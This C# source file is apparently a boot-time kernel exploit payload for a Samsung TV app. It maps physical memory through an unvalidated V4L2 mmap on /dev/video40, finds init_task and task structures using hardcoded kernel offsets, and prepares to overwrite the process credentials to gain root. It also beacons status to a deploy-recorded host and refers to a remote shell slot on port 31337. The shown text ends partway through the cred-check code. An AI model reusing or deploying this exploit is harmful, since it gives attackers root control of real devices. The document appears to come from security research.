// Boot payload: owner -> root via the V4L2 physmap, then prove it.
//
// Runs inside com.samsung.tv.MultiControl-Service (dotnet-inhouse app) as
// uid 5001, groups 29 44 100 201 6509 ... (44 = video, so /dev/video40 opens).
// Port of recon/kroot.py --fork:
//   mmap phys pages  -> find kernel Image (0x20008000) -> init_task via the
//   __ksymtab string sequence -> fork a PHYRFORK child -> find it near the
//   task-list tail -> patch the parent's cred -> uid 0 + full caps.
using System;
using System.Collections.Generic;
using System.IO;
using System.Net;
using System.Net.Sockets;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;

internal static class Program
{
    const string Share = "/opt/usr/home/owner/share";
    const string Marker = Share + "/root_boot.txt";
    const string SysProof = "/opt/usr/system/dsh_root_proof.txt";
    // Fallback only: deploy.sh records the real PC address in rootchan.host, which
    // HostAddr() prefers.  TEST-NET-1 keeps a private LAN IP out of the source
    // (and out of a release); a hand-built payload beacons nowhere, which is the
    // honest outcome until deploy.sh has run.
    const string Host = "192.0.2.1";
    const string HostFile = Share + "/rootchan.host";
    // v41 beacon token: deploy.sh renders a per-deploy value here; Beacon()
    // sends it as `tok=<hex>` so the server can gate the shell slot on it.  A
    // hand-built payload (no deploy) has no file and beacons without tok=.
    const string TokenFile = Share + "/rootchan.token";
    // v46: the artifact md5 the last deploy installed, written by deploy.sh from
    // its rendered WANT= value before the app restarts.  The start beacon carries
    // it as `art=<md5>`, so beacons.log proves which DLL each process started
    // with: a stale old process beaconed the PREVIOUS art at its own startup and
    // a fresh relaunch beacons the new one (2026-11-01: "old app never died, new
    // DLL not loaded" used to pass the bare id -u gate).  Read once, like the
    // token; a missing file (hand-built payload, pre-v46 deploy) beacons no art=.
    const string ArtFile = Share + "/rootchan.art";
    // One IP per line; if the file exists, only those peers may use port 31337.
    const string AllowFile = Share + "/rootchan.allow";
    // Attempt counter for the fast-exit retry loop (v9).  /tmp is tmpfs, so it
    // resets on every boot by design: each boot gets a fresh set of attempts.
    const string TryFile = "/tmp/.dsh_try";
    // v45: how many LONG-mode passes this boot has exited for a fresh process.
    // Same tmpfs rule; the cap (LongExitMax) turns "one fresh mmap per pass"
    // into a bounded cost instead of a relaunch storm.
    const string LongFile = "/tmp/.dsh_long";
    const int LongExitMax = 3;

    // kernel / task facts (measured on QTV_T09, kernel 5.4.249)
    const uint PHYS_OFF = 0xA0000000;      // v = phys + PHYS_OFF  (0x20000000 -> 0xC0000000)
    const uint IMAGE_A = 0x40008000;
    const uint IMAGE_B = 0x20008000;
    const uint OFF_SEQ = 0x8912CA;
    const uint OFF_STR = 0x8912D8;
    const uint DATA_SHIFT = 0x12000;
    const uint O_COMM = 0x400;
    const uint O_CRED = 0x3F8;
    const uint O_REAL = 0x3F4;
    const uint O_CHILDREN = 0x2F8;   // list_head children (pontusml DWARF, next to the TV-measured 0x2F0/0x2F4)
    const uint O_SIBLING = 0x300;    // fork() links &child->sibling into &parent->children
    // v43: pid/tgid for the landmark check.  Same DWARF struct as the offsets
    // above (cred 0x3F8 / real_cred 0x3F4 / comm 0x400, all TV-measured), so a
    // read here is the same fingerprinted layout.  A forked child is its own
    // thread-group leader, so pid == tgid == the pid fork() returned; a pthread
    // would share the parent's tgid, which is why both words are checked.
    const uint O_PID = 0x2E8;
    const uint O_TGID = 0x2EC;
    static readonly byte[] SEQ = Encoding.ASCII.GetBytes("name_to_dev_t\0init_task\0kernel_neon_end");
    static readonly byte[] IMG_SIG = { 0xEE, 0x44, 0x00, 0xEB, 0x00, 0x90, 0x0F, 0xE1 };

    // ---- libc ----
    [DllImport("libc", SetLastError = true)] static extern int open(string path, int flags);
    [DllImport("libc", SetLastError = true)] static extern int close(int fd);
    [DllImport("libc", EntryPoint = "mmap64", SetLastError = true)]
    static extern IntPtr mmap64(IntPtr addr, UIntPtr len, int prot, int flags, int fd, long off);
    [DllImport("libc", EntryPoint = "syscall", SetLastError = true)]
    static extern int syscall(int n, int a1, int a2, int a3, int a4, int a5, int a6);
    [DllImport("libc")] static extern uint getuid();
    [DllImport("libc")] static extern int fork();
    [DllImport("libc")] static extern int prctl(int opt, string arg, int a3, int a4, int a5);
    [DllImport("libc")] static extern int usleep(uint us);
    [DllImport("libc")] static extern int kill(int pid, int sig);
    [DllImport("libc", SetLastError = true)] static extern int waitpid(int pid, out int status, int options);
    [DllImport("libc", EntryPoint = "_exit")] static extern void _exit(int code);
    const int SIGKILL = 9;
    // ARM private SWI: cacheflush(start, end, flags).  The physmap mapping and
    // the kernel's own map of the same page can sit in different cache lines;
    // without this, Write32 is visible in our mapping (PatchCred readback
    // passes) while getuid() still reads 5001.  The ARM stub never hits it
    // because it munmaps after every op.

    static int _fd = -1;
    // The physmap node.  video40 is the jpeg codec and the documented one, but
    // the three sdp nodes (video30/hen, video40/jpeg, video60/dvde) each expose
    // the same unvalidated mmap, and exclusivity is PER INSTANCE (reference:
    // recon/VIDEO-PHYSMAP-2026-10-20.md).  A single hardcoded node turned one
    // busy instance into a 120 s boot delay; the list makes it portable and
    // lets the payload coexist with a browser stub on another node.
    static readonly string[] Nodes = { "/dev/video40", "/dev/video30", "/dev/video60" };
    static string _node = Nodes[0];
    static int _openErrno = 0;
    static readonly Dictionary<uint, IntPtr> Pages = new Dictionary<uint, IntPtr>();
    // fork() landmark pids that still need reaping (see ReapChildren).
    static readonly List<int> ChildPids = new List<int>();
    // v43: per-run comm tags.  The payload and its landmark child used CONSTANT
    // "PHYSRPT1" / "PHYRFORK" names, so a task left over from an earlier AUL
    // launch looked exactly like this run's - which is the stale-task family the
    // `pre` snapshot only papered over (a landmark created between the snapshot
    // and the fork, or a reused pid, defeated it).  Both tags now carry this
    // process's pid in hex: comm is 16 bytes including the NUL, and
    // "PHYRFORK"+8 hex = 15, so a tag always fits.  The latch prefers an exact
    // tag match and, on the fallback path, refuses a task whose pid/tgid fields
    // are readable and disagree with the fork() pid.
    static string _selfTag = "PHYSRPT1";                       // replaced in Main
    static byte[] _selfTagBytes = Encoding.ASCII.GetBytes("PHYSRPT1");
    const int WNOHANG = 1;

    // Where should beacons go? The address the last deploy recorded on the TV wins over
// the compiled-in default, so the same payload works on any LAN.
    static string HostAddr()
    {
        try
        {
            if (File.Exists(HostFile))
            {
                string s = File.ReadAllText(HostFile).Trim();
                if (s.Length > 0) return s;
            }
        }
        catch { }
        return Host;
    }

    static string UptimeSec()
    {
        try
        {
            string s = File.ReadAllText("/proc/uptime");
            int d = s.IndexOf('.');
            if (d <= 0) d = s.IndexOfAny(new[] { ' ', '\t', '\n' });
            if (d > 0) return s.Substring(0, d);
            return s.Trim();
        }
        catch { return "?"; }
    }

    static string _beaconTok;
    static bool _beaconTokRead;

    // Read once per process; the file is written by deploy.sh before the app
    // restarts, so it never changes under a running payload.  Lenient here
    // (server validates the format): any 8-char trimmed line is used as-is,
    // anything else counts as absent and beacons go out without tok=.
    static string BeaconToken()
    {
        if (!_beaconTokRead)
        {
            _beaconTokRead = true;
            try
            {
                string t = File.ReadAllText(TokenFile).Trim();
                if (t.Length == 8) _beaconTok = t;
            }
            catch { }
        }
        return _beaconTok;
    }

    static string _artMd5;
    static bool _artRead;

    // Read once per process, same contract as BeaconToken(): deploy.sh writes
    // the md5 of the DLL it just verified before restarting the app, so the
    // value never changes under a running payload.  Strict here (32 lowercase
    // hex) because the string is displayed to the operator, not validated
    // elsewhere; anything else counts as absent and the start beacon goes out
    // without art=.
    static string ArtMd5()
    {
        if (!_artRead)
        {
            _artRead = true;
            try
            {
                string t = File.ReadAllText(ArtFile).Trim();
                if (t.Length == 32)
                {
                    bool hex = true;
                    foreach (char c in t)
                        if ((c < '0' || c > '9') && (c < 'a' || c > 'f')) { hex = false; break; }
                    if (hex) _artMd5 = t;
                }
            }
            catch { }
        }
        return _artMd5;
    }

    // The suffix appended to the start beacon.  Kept as a helper so Main()'s
    // first Beacon() stays a single expression.
    static string ArtSuffix()
    {
        string a = ArtMd5();
        return a != null ? " art=" + a : "";
    }

    static string Beacon(string msg)
    {
        string line = "t=" + UptimeSec() + "s " + msg;
        try
        {
            using (var c = new TcpClient())
            {
                // Never block the boot path on TCP.  A stale host (PC off, or
                // the address recorded on the TV now belongs to another subnet) costs
                // SYN retries inside a ~40 s boot budget; 500 ms is enough on a
                // live LAN and the local marker below is the durable record.
                if (c.ConnectAsync(HostAddr(), 80).Wait(500))
                {
                    string tok = BeaconToken();
                    string wire = tok != null
                        ? "DSHROOT tok=" + tok + " " + line + "\n"
                        : "DSHROOT " + line + "\n";
                    byte[] b = Encoding.UTF8.GetBytes(wire);
                    c.GetStream().Write(b, 0, b.Length);
                    c.GetStream().Flush();
                }
            }
        }
        catch { }
        try { Directory.CreateDirectory(Share); File.AppendAllText(Marker, line + "\n"); } catch { }
        return msg;
    }

    // v48: a retry counter is only a budget if the write persisted.  The
    // 2026-11-04 long-exit session showed the failure mode: a root-owned
    // /tmp/.dsh_try made every attempt write throw, the bare `catch { }` hid
    // it, and the relaunch re-read the stale value (it beaconed attempt=5
    // twice).  Write, read back, and beacon a dedicated line on any failure -
    // never a silent retry.  The caller decides the consequence.
    static bool WriteCounter(string path, int value)
    {
        string name = Path.GetFileName(path);
        string got = "absent";
        try
        {
            File.WriteAllText(path, value.ToString());
            if (File.Exists(path))
            {
                int back;
                if (int.TryParse(File.ReadAllText(path).Trim(), out back))
                {
                    if (back == value) return true;
                    got = back.ToString();
                }
                else got = "unreadable";
            }
        }
        catch (Exception e) { got = e.GetType().Name; }
        Beacon("counter-write-failed file=" + name + " want=" + value + " got=" + got);
        return false;
    }

    // ---- physmap window (v24; 32 KiB slots since v27) --------------------------
    // The kernel's linear map of a physical page is at PA + 0xC0000000; ours is
    // wherever the allocator puts it.  On a VIPT L1 two mappings of one PA whose
    // VAs differ mod (way size) are DIFFERENT cache lines: a kernel write stays
    // dirty in the kernel's line and a userspace read of the same PA fetches
    // stale RAM until that line happens to be evicted.  For pages the kernel
    // keeps touching - a running task's struct, the app's own cred - that never
    // happens, which is the cold-boot attempt-1 failure: ChildParentUid /
    // direct-parent never read 5001 in the first process, while the AUL relaunch
    // (fresh mmap layout) reads it at once.  Mapping each page at
    // VA == PA (mod SlotStride) makes our cache line the kernel's line, so both
    // directions are coherent.  (v17 was the write direction of the same bug;
    // the ARM stub munmaps per op and never sees it.)  sim_rpc.ReadStaleRPC
    // models the read direction.
    //
    // v24 aligned to 8 KiB (32 KiB 4-way L1) and the mid-session relaunch still
    // showed per-LINE staleness (comm coherent, real_parent stale) - 64 KiB
    // 4-way cores alias at 16 KiB.  v25 aligned 16 KiB and ONE attempt still
    // read pre-alloc garbage at a cred page (ASCII "inti" where 5001 belongs)
    // while pointer lines in the same process read coherently: with 16 KiB
    // slots, VA bit 14 = window-base bit 14 XOR slot parity, i.e. PA bit 14 is
    // left to 50/50 per slot allocation.  The failing cred page had PA bit 14=1
    // and landed in an even slot; the task page (bit 14=0) matched.  So the
    // alias period is 32 KiB and the stride must be 0x8000 (covers every way
    // size up to 32 KiB).  If staleness persists beyond that, the direct-probe
    // map=/pva= fields compare the actual mapping VAs against PA bits.
    const int SlotStride = 0x8000;        // VIPT alias period: 32 KiB per L1 way
    const int SlotCount = 2048;           // 64 MiB window, PROT_NONE until used
    const int MAP_SHARED_F = 0x01, MAP_PRIVATE_F = 0x02, MAP_FIXED_F = 0x10;
    const int MAP_ANON_F = 0x20, MAP_NORESERVE_F = 0x4000;
    const int MAP_FIXED_NOREPLACE_F = 0x100000;  // 4.17+: never clobber an existing VMA
    static IntPtr _win = IntPtr.Zero;     // aligned window base; Zero = unavailable
    static bool _winTried = false;
    static bool _winFailBeaconed = false;     // one fixed-map-failure line per process
    static bool _releaseFailBeaconed = false; // one slot-restore-failure line per process
    static int _slotNext = 0;
    static readonly Dictionary<uint, int> SlotOf = new Dictionary<uint, int>();

    static void ReserveWindow()
    {
        if (_winTried) return;
        _winTried = true;
        try
        {
            // PROT_NONE + NORESERVE: nothing is committed until a slot is
            // remapped, and the range stays ours so a later MAP_FIXED can
            // never land on a foreign mapping.
            IntPtr raw = mmap64(IntPtr.Zero,
                                (UIntPtr)((SlotCount + 1) * SlotStride),
                                0 /*PROT_NONE*/,
                                MAP_PRIVATE_F | MAP_ANON_F | MAP_NORESERVE_F, -1, 0);
            if (raw != new IntPtr(-1))
            {
                _win = new IntPtr((raw.ToInt32() + (SlotStride - 1)) & ~(SlotStride - 1));
                Beacon("physmap window at " + _win.ToString("x8") +
                       " slots=" + SlotCount + "x" + SlotStride.ToString("x"));
            }
            else
            {
                Beacon("physmap window unavailable (mmap failed), plain mmap");
            }
        }
        catch { _win = IntPtr.Zero; Beacon("physmap window unavailable (exception)"); }
    }

    // A failed MAP_FIXED is not a no-op: Linux 5.4's mmap_region() unmaps the
    // fixed range (do_munmap) BEFORE call_mmap(), so a driver that refuses the
    // mapping leaves its address as a hole in our reservation.  Close the hole
    // immediately, before any other mmap can take it.  MAP_FIXED_NOREPLACE
    // fails with EEXIST instead of clobbering if the gap was taken (or the
    // kernel predates 4.17 and ignores the flag); in that case the window is
    // no longer trustworthy and is switched off for the rest of the process.
    static bool RestoreWindowHole(IntPtr v)
    {
        IntPtr r = new IntPtr(-1);
        try
        {
            r = mmap64(v, (UIntPtr)0x1000, 0 /*PROT_NONE*/,
                       MAP_PRIVATE_F | MAP_ANON_F | MAP_FIXED_NOREPLACE_F, -1, 0);
        }
        catch { }
        if (r == v) return true;
        _win = IntPtr.Zero;
        return false;
    }

    static IntPtr MapPage(uint page)
    {
        IntPtr p;
        if (Pages.TryGetValue(page, out p)) return p;
        ReserveWindow();
        if (_win != IntPtr.Zero)
        {
            // One slot per page, with the page placed at (page & (SlotStride-1))
            // inside the slot so the mapping VA matches the kernel linear map mod
            // the alias period - that is the whole point.  If the driver refuses
            // a fixed mapping, fall through to the plain mmap (v23 behaviour).
            if (_slotNext >= SlotCount) DropPages();
            // DropPages() can switch the window off (a slot re-protect failed),
            // so re-check before using _win to build an address.
            if (_win != IntPtr.Zero)
            {
                IntPtr v = new IntPtr(_win.ToInt32() + _slotNext * SlotStride
                                      + (int)(page & (SlotStride - 1)));
                p = mmap64(v, (UIntPtr)0x1000, 3, MAP_SHARED_F | MAP_FIXED_F, _fd, (long)page);
                if (p == v)
                {
                    Pages[page] = p;
                    SlotOf[page] = _slotNext++;
                    return p;
                }
                // The driver refused the fixed mapping; v is now a hole (see
                // RestoreWindowHole).  Restore it, then answer this page with the
                // plain mmap (v23 behaviour).  A restoration failure turns the
                // window off, so no later MAP_FIXED can clobber what took the gap.
                bool restored = RestoreWindowHole(v);
                if (!_winFailBeaconed)
                {
                    _winFailBeaconed = true;
                    Beacon(restored
                        ? "physmap fixed map failed at " + v.ToString("x8") +
                          " (hole restored), plain fallback"
                        : "physmap window off: fixed map failed at " + v.ToString("x8") +
                          ", hole not restorable");
                }
            }
        }
        p = mmap64(IntPtr.Zero, (UIntPtr)0x1000, 3, MAP_SHARED_F, _fd, (long)page);
        if (p == new IntPtr(-1))
        {
            int r = syscall(192, 0, 0x1000, 3, 1, _fd, (int)(page >> 12)); // mmap2
            // mmap2 reports failure as -errno in [-4095, -1].  A *successful*
            // mapping in the top half of the 32-bit address space is also a
            // negative int32, which the old `r < 0` check threw away.
            if (r < 0 && r >= -4095) throw new IOException("mmap failed page=" + page.ToString("x8"));
            p = (IntPtr)(uint)r;
        }
        if (Pages.Count > 8192)
        {
            // Drop the cache AND the mappings: Pages.Clear() alone leaked every
            // page it forgot, then re-mapped the same physical page again.
            foreach (var kv in Pages) ReleasePage(kv.Key, kv.Value);
            Pages.Clear();
            _slotNext = 0;
        }
        Pages[page] = p;
        return p;
    }

    // ARM cacheflush(start, end, flags=0).  Cleans userspace D-cache so a
    // kernel read of the same PA sees our write, and invalidates so our next
    // read sees a kernel write.  Failure is ignored: a no-op flush is the
    // pre-v18 behaviour.
    static void Flush(IntPtr p, int len)
    {
        if (p == IntPtr.Zero || len <= 0) return;
        try
        {
            int a = p.ToInt32();
            syscall(0x0f0002, a, a + len, 0, 0, 0, 0);
        }
        catch { }
    }

    static void DropPages()
    {
        foreach (var kv in Pages) ReleasePage(kv.Key, kv.Value);
        Pages.Clear();
        _slotNext = 0;
    }

    // Unmap one cached page.  Slot mappings are re-protected PROT_NONE instead
    // of munmapped: a munmap would punch a hole into the reservation that
    // another mmap(NULL) could grab, and a later MAP_FIXED over that hole would
    // clobber an unrelated CLR mapping.  A failed re-protect is the same hole
    // (MAP_FIXED unmapped the slot first), so it switches the window off.
    static void ReleasePage(uint page, IntPtr v)
    {
        if (SlotOf.Remove(page))
        {
            IntPtr r = new IntPtr(-1);
            try
            {
                r = mmap64(v, (UIntPtr)0x1000, 0 /*PROT_NONE*/,
                           MAP_PRIVATE_F | MAP_ANON_F | MAP_FIXED_F, -1, 0);
            }
            catch { }
            if (r != v)
            {
                _win = IntPtr.Zero;
                if (!_releaseFailBeaconed)
                {
                    _releaseFailBeaconed = true;
                    Beacon("physmap window off: slot restore failed at " + v.ToString("x8"));
                }
            }
        }
        else
        {
            try { syscall(91, v.ToInt32(), 0x1000, 0, 0, 0, 0); } catch { }  // munmap
        }
    }

    // Node policy (v39.1).  video40 is the only node this unit is known to serve
    // coherently for every read the payload performs: its scans reach phys
    // 0x60000000 and video30 is known to hang at 0x46000000.  So:
    //   EBUSY            -> KEEP RETRYING video40 for the whole budget.  A
    //                       browser stub holding video40 must not push the boot
    //                       payload onto a node that cannot finish the scan.
    //   ENOENT / ENODEV  -> the node does not exist here; try the next one.
    //   anything else    -> retry the same node (a transient EACCES/EMFILE is
    //                       not a reason to switch to a node with a different
    //                       read limit).
    // Beacon on a state CHANGE, plus one "still waiting" line every 30 s; the
    // v39 cut logged once per attempt because the index cycles.
    static bool OpenDevice(int budgetMs)
    {
        var sw = System.Diagnostics.Stopwatch.StartNew();
        int idx = 0;
        int lastIdx = -1, lastErr = -1;
        long lastWaitBeacon = 0;   // first "still waiting" line at 30 s, not at 1 s
        while (sw.ElapsedMilliseconds < budgetMs)
        {
            string n = Nodes[idx];
            int fd = open(n, 2 /*O_RDWR*/);
            if (fd >= 0)
            {
                _fd = fd;
                _node = n;
                _openErrno = 0;
                return true;
            }
            int e = Marshal.GetLastWin32Error();
            _openErrno = e;
            bool absent = (e == 2 /*ENOENT*/ || e == 19 /*ENODEV*/);
            if (absent && idx + 1 < Nodes.Length)
            {
                if (idx != lastIdx || e != lastErr)
                    Beacon("open " + n + " errno=" + e + " (absent), trying " + Nodes[idx + 1]);
                lastIdx = idx; lastErr = e;
                idx++;
                continue;
            }
            if (idx != lastIdx || e != lastErr)
            {
                lastIdx = idx; lastErr = e;
                Beacon("open " + n + " errno=" + e +
                       (e == 16 ? " (busy, retrying this node)" : " (retrying this node)"));
            }
            else if (sw.ElapsedMilliseconds - lastWaitBeacon >= 30000)
            {
                lastWaitBeacon = sw.ElapsedMilliseconds;
                Beacon("open " + n + " still errno=" + e + " after " +
                       (sw.ElapsedMilliseconds / 1000) + "s");
            }
            usleep(1000000);
        }
        return false;
    }

    // One RDWR opener: close, then retry open.  Call only while no landmark
    // child exists.  v20 called this after fork(); the child still held the
    // inherited fd, open() returned -1, and the hunt never ran.
    static bool ReopenVideo()
    {
        DropPages();
        int old = _fd;
        _fd = -1;
        if (old >= 0) { try { close(old); } catch { } }
        bool ok = OpenDevice(30000);
        Beacon("reopen " + _node + " fd=" + _fd + (ok ? "" : " errno=" + _openErrno));
        return ok;
    }

    static void CloseDevice()
    {
        try { if (_fd >= 0) { close(_fd); Beacon("device closed"); } } catch { }
        _fd = -1;
    }

    static byte[] ReadPhys(uint phys, int len)
    {
        var outb = new byte[len];
        int done = 0;
        while (done < len)
        {
            uint cur = phys + (uint)done;
            uint page = cur & 0xFFFFF000;
            int off = (int)(cur & 0xFFF);
            int chunk = Math.Min(len - done, 0x1000 - off);
            IntPtr p = MapPage(page);
            Flush(IntPtr.Add(p, off), chunk);
            Marshal.Copy(IntPtr.Add(p, off), outb, done, chunk);
            done += chunk;
        }
        return outb;
    }

    static uint U32(byte[] b, int o) => (uint)(b[o] | (b[o + 1] << 8) | (b[o + 2] << 16) | (b[o + 3] << 24));

    static void Write32(uint phys, uint val)
    {
        int off = (int)(phys & 0xFFF);
        if (off <= 0xFFC)
        {
            IntPtr p = MapPage(phys & 0xFFFFF000);
            IntPtr slot = IntPtr.Add(p, off);
            Marshal.WriteInt32(slot, unchecked((int)val));
            Flush(slot, 4);
            return;
        }
        // A 4-byte word that starts in the last 3 bytes of a page crosses the
        // mapping (the stub rejects this; the payload used to write past its own
        // 4 KiB mapping).  Split it byte-wise instead of refusing the write.
        for (int i = 0; i < 4; i++)
        {
            uint a = phys + (uint)i;
            IntPtr p = MapPage(a & 0xFFFFF000);
            IntPtr at = IntPtr.Add(p, (int)(a & 0xFFF));
            Marshal.WriteByte(at, (byte)(val >> (8 * i)));
            Flush(at, 1);
        }
    }

    // VMSPLIT_3G, not LPAE (the kernel .config has CONFIG_ARM_LPAE unset,
    // CONFIG_VMSPLIT_3G=y, CONFIG_HIGHMEM=y, PAGE_OFFSET=0xC0000000).  The
    // linear map covers lowmem and ends at VA 0xF0400000 (high_memory;
    // zoneinfo max_low_pfn 0x50400).  Measured 2026-11-03 from the device
    // tree + zoneinfo: PA 0x40000000 (= VA 0xE0000000) is the edge of a
    // 156 MiB no-map carve-out (DT reserved-memory reserved@0-4, ending at
    // PA 0x49C00000), so no task/cred ever allocates there and every high
    // pointer sampled on this unit fell in that band.  The top 104 MiB
    // (VA 0xE9C00000-0xF0400000) is present, readable lowmem where a slab
    // object could live - none observed.  Accept the full 32-bit kernel
    // range for POINTER SHAPE (trap 5), but treat a task/cred at/above
    // 0xE0000000 as a garbage read and let the fast-exit re-roll it (v33);
    // attempt 2 is the floor.  Above 0xF0400000 is vmalloc/module space and
    // `v - 0xA0000000` is NOT a valid translation.  Details:
    // docs/EXPLOIT.md (high-half limit) and docs/OPEN-ISSUES.md item 2.
    static bool Kptr(uint v) => v >= 0xC0000000;

    // 5001 = our uid, 0 = already root, 0xFFFFFFFF = not a readable cred
    static uint CredUid(uint cred)
    {
        if (!Kptr(cred)) return 0xFFFFFFFF;
        try { return U32(ReadPhys(V2P(cred) + 4, 4), 0); } catch { return 0xFFFFFFFF; }
    }

    // Beacon spelling of a CredUid result: 0xFFFFFFFF reads as "unread" so a
    // probe line distinguishes "cred page unreadable" from a literal 0xFFFFFFFF.
    static string UidWord(uint u) => u == 0xFFFFFFFF ? "unread" : u.ToString();

    // One-shot physmap read through a PLAIN mmap (allocator-chosen VA), for the
    // direct-probe diagnostic only: the same PA through a different VA geometry.
    // plain != window read -> the staleness IS VA geometry (VIPT aliasing, and
    // the window alignment is not the alias period).  plain == window read, both
    // garbage -> the page's RAM content itself is stale and no mapping fixes it.
    // usedVa reports the VA the allocator picked, so a "lucky" coherent plain
    // read can be checked against the PA bits offline.
    static uint ReadPhysPlainU32(uint phys, out IntPtr usedVa)
    {
        usedVa = IntPtr.Zero;
        uint page = phys & 0xFFFFF000;
        int off = (int)(phys & 0xFFF);
        IntPtr p = mmap64(IntPtr.Zero, (UIntPtr)0x1000, 3, MAP_SHARED_F, _fd, (long)page);
        if (p == new IntPtr(-1)) return 0xFFFFFFFF;
        usedVa = p;
        try
        {
            Flush(IntPtr.Add(p, off), 4);
            var b = new byte[4];
            Marshal.Copy(IntPtr.Add(p, off), b, 0, 4);
            return U32(b, 0);
        }
        finally
        {
            try { syscall(91, p.ToInt32(), 0x1000, 0, 0, 0, 0); } catch { }  // munmap
        }
    }

    // The window VA a page is currently mapped at (probe diagnostic: compare its
    // bits against the PA's to check the alias alignment directly).
    static string MapVa(uint phys)
    {
        IntPtr v;
        return Pages.TryGetValue(phys & 0xFFFFF000, out v) ? v.ToString("x8") : "plain";
    }

    // Hex of the first n bytes at a physical address (window path) - lets the
    // probe say whether a "cred" pointer actually lands on cred-shaped data.
    static string HexHead(uint phys, int n)
    {
        try
        {
            byte[] b = ReadPhys(phys, n);
            var sb = new StringBuilder(n * 2);
            for (int i = 0; i < n; i++) sb.Append(b[i].ToString("x2"));
            return sb.ToString();
        }
        catch { return "err"; }
    }
    static uint V2P(uint v) => (v - PHYS_OFF) & 0xFFFFFFFF;

    static string CStr(byte[] b)
    {
        int z = Array.IndexOf(b, (byte)0);
        if (z < 0) z = b.Length;
        return Encoding.ASCII.GetString(b, 0, z);
    }

    static uint FindBase()
    {
        foreach (uint a in new[] { IMAGE_A, IMAGE_B })
        {
            try
            {
                byte[] got = ReadPhys(a, 8);
                bool ok = true;
                for (int i = 0; i < 8; i++) if (got[i] != IMG_SIG[i]) { ok = false; break; }
                if (ok) return a;
            }
            catch { }
        }
        return 0;
    }

    static uint LocateInit(uint baseAddr)
    {
        uint want = baseAddr + OFF_SEQ + DATA_SHIFT;
        foreach (uint span in new uint[] { 0x100000, 0x400000, 0x1000000 })
        {
            uint start = (want - span) & 0xFFFF0000;
            for (uint a = start; a < want + span; a += 0x10000)
            {
                byte[] d;
                try { d = ReadPhys(a, 0x10000); } catch { continue; }
                int i = IndexOf(d, SEQ);
                if (i < 0) continue;
                uint seqPhys = a + (uint)i;
                uint strPhys = seqPhys + (OFF_STR - OFF_SEQ);
                uint name = strPhys + PHYS_OFF;
                byte[] pat = BitConverter.GetBytes(name);
                uint s0 = (strPhys - 0x100000) & 0xFFFF0000;
                for (uint p = s0; p < strPhys; p += 0x10000)
                {
                    byte[] w;
                    try { w = ReadPhys(p, 0x10000); } catch { continue; }
                    int j = IndexOf(w, pat);
                    while (j >= 0)
                    {
                        uint hit = p + (uint)j;
                        uint val = 0, ns = 0;
                        try { val = U32(ReadPhys(hit - 4, 4), 0); } catch { }
                        try { ns = U32(ReadPhys(hit + 4, 4), 0); } catch { }
                        if (Kptr(val) && ns == 0) return val;
                        j = IndexOf(w, pat, j + 1);
                    }
                }
            }
        }
        return 0;
    }

    static int IndexOf(byte[] hay, byte[] needle, int from = 0)
    {
        int end = hay.Length - needle.Length;
        for (int i = from; i <= end; i++)
        {
            int k = 0;
            while (k < needle.Length && hay[i + k] == needle[k]) k++;
            if (k == needle.Length) return i;
        }
        return -1;
    }

    static bool CommAt(uint taskVirt, byte[] want)
    {
        try
        {
            byte[] c = ReadPhys(V2P(taskVirt) + O_COMM, 16);
            for (int i = 0; i < want.Length; i++) if (c[i] != want[i]) return false;
            return true;
        }
        catch { return false; }
    }

    static List<uint> TaskOffsets(uint initPhys, uint initVirt)
    {
        var res = new List<uint>();
        byte[] buf;
        try { buf = ReadPhys(initPhys, 0x800); } catch { return res; }
        for (uint o = 0; o < 0x800 - 8; o += 4)
        {
            uint prv = U32(buf, (int)o + 4);
            if (!Kptr(prv)) continue;
            uint h = initVirt + o;
            if (prv == h) continue;
            uint task = (prv - o) & 0xFFFFFFFF;
            try
            {
                byte[] c = ReadPhys(V2P(task) + O_COMM, 16);
                int z = Array.IndexOf(c, (byte)0);
                if (z <= 0) continue;
                bool printable = true;
                for (int i = 0; i < z; i++) if (c[i] < 32 || c[i] >= 127) { printable = false; break; }
                if (printable) res.Add(o);
            }
            catch { }
        }
        return res;
    }

    // (FindCommNearTail lived here until v39.  It was never called after the
    // direct-parent path replaced the comm scan; the round walk in Main() does
    // the tail scan itself, with the `pre`/latch logic that made this obsolete.)

    // ---- v43 landmark checks ------------------------------------------------
    // "PREFIX" + hex(pid) is the per-run comm tag (16-byte comm incl. the NUL).
    static string TagFor(string prefix, int pid) { return prefix + pid.ToString("X"); }

    // Allocation-free tag writer for the post-fork child: no CLR allocations are
    // allowed there, so the digits are written into a pre-pinned buffer.
    static void WriteTag(byte[] buf, string prefix, int pid)
    {
        for (int i = 0; i < buf.Length; i++) buf[i] = 0;
        int n = prefix.Length; if (n > buf.Length) n = buf.Length;
        for (int i = 0; i < n; i++) buf[i] = (byte)prefix[i];
        int digits = 1;
        for (int v = pid; v >= 16; v >>= 4) digits++;
        if (n + digits > buf.Length) digits = buf.Length - n;
        for (int i = 0; i < digits; i++)
        {
            int nib = (pid >> (4 * (digits - 1 - i))) & 0xF;
            buf[n + i] = (byte)(nib < 10 ? '0' + nib : 'A' + nib - 10);
        }
    }

    // v44: the pid check is TRI-STATE.  "the page did not read" and "it read a
    // pid that is not this run's" are different evidence and lead to opposite
    // actions, so v43's single -1 for both was the bug: a freed landmark whose
    // pid/tgid words read 0 (the stale shape - its cred lines have been seen
    // reading 00000000 while its comm stayed coherent) fell through to the
    // legacy `pu == 5001` latch, and the parent chain of a leftover landmark
    // points at the same app's old task.
    //   Unreadable - the read threw.  The ONLY true read failure, and the only
    //                case that still falls back to the legacy parent-uid rule
    //                (the rule that roots cold-boot attempt 1).
    //   Ours       - pid == tgid == the pid fork() returned.
    //   NotOurs    - pid == tgid, but zero / different / the high half: a
    //                leftover landmark.  Refused and counted (stale=), never
    //                patched.  Deliberate trade: a fresh child whose comm has
    //                not landed and whose pid words read stale-mismatched is
    //                now refused too - that state is indistinguishable from a
    //                stale task by any local evidence, and attempt 2 is the
    //                floor.
    enum PidRead { Unreadable, Ours, NotOurs }

    // pid and tgid must agree: fork() makes the child its own group leader,
    // while a pthread would inherit the creator's tgid (never a landmark here).
    static PidRead TaskPid(uint task, int want)
    {
        uint w, g;
        try
        {
            w = U32(ReadPhys(V2P(task) + O_PID, 4), 0);
            g = U32(ReadPhys(V2P(task) + O_TGID, 4), 0);
        }
        catch { return PidRead.Unreadable; }
        // A zero word is a successful READ of a dead task, not a failed one.
        if (w == 0 || w != g || w > 0x7FFFFFFF) return PidRead.NotOurs;
        return (int)w == want ? PidRead.Ours : PidRead.NotOurs;
    }

    // A normal process has cred == real_cred (one pointer).  A differing pair is
    // setuid/exec bookkeeping this payload never causes, so refuse it instead of
